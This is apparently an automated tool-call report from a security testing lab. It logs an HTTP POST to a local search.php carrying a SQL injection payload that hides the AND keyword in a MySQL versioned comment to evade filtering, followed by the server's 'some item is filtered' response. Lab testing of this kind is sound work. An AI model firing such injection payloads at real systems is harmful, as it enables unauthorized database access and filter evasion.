# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3JWqk7Xqs9JMm7oJJgpAmq5tkQA

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'username=admin'' /*!50000AND*/ 1=1-- '
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (298 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 49
Content-Type: application/x-www-form-urlencoded

username=admin%27+%2F%2A%2150000AND%2A%2F+1%3D1--
[info] remote 127.0.0.1:8080 is open
[info] dns: 105ns, connect: 169.018µs, server: 2.119398ms, total: 2.630776ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:298] saved to /home/djx/yakit-projects/temp/http-request-455014661.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-66368335.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:08:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
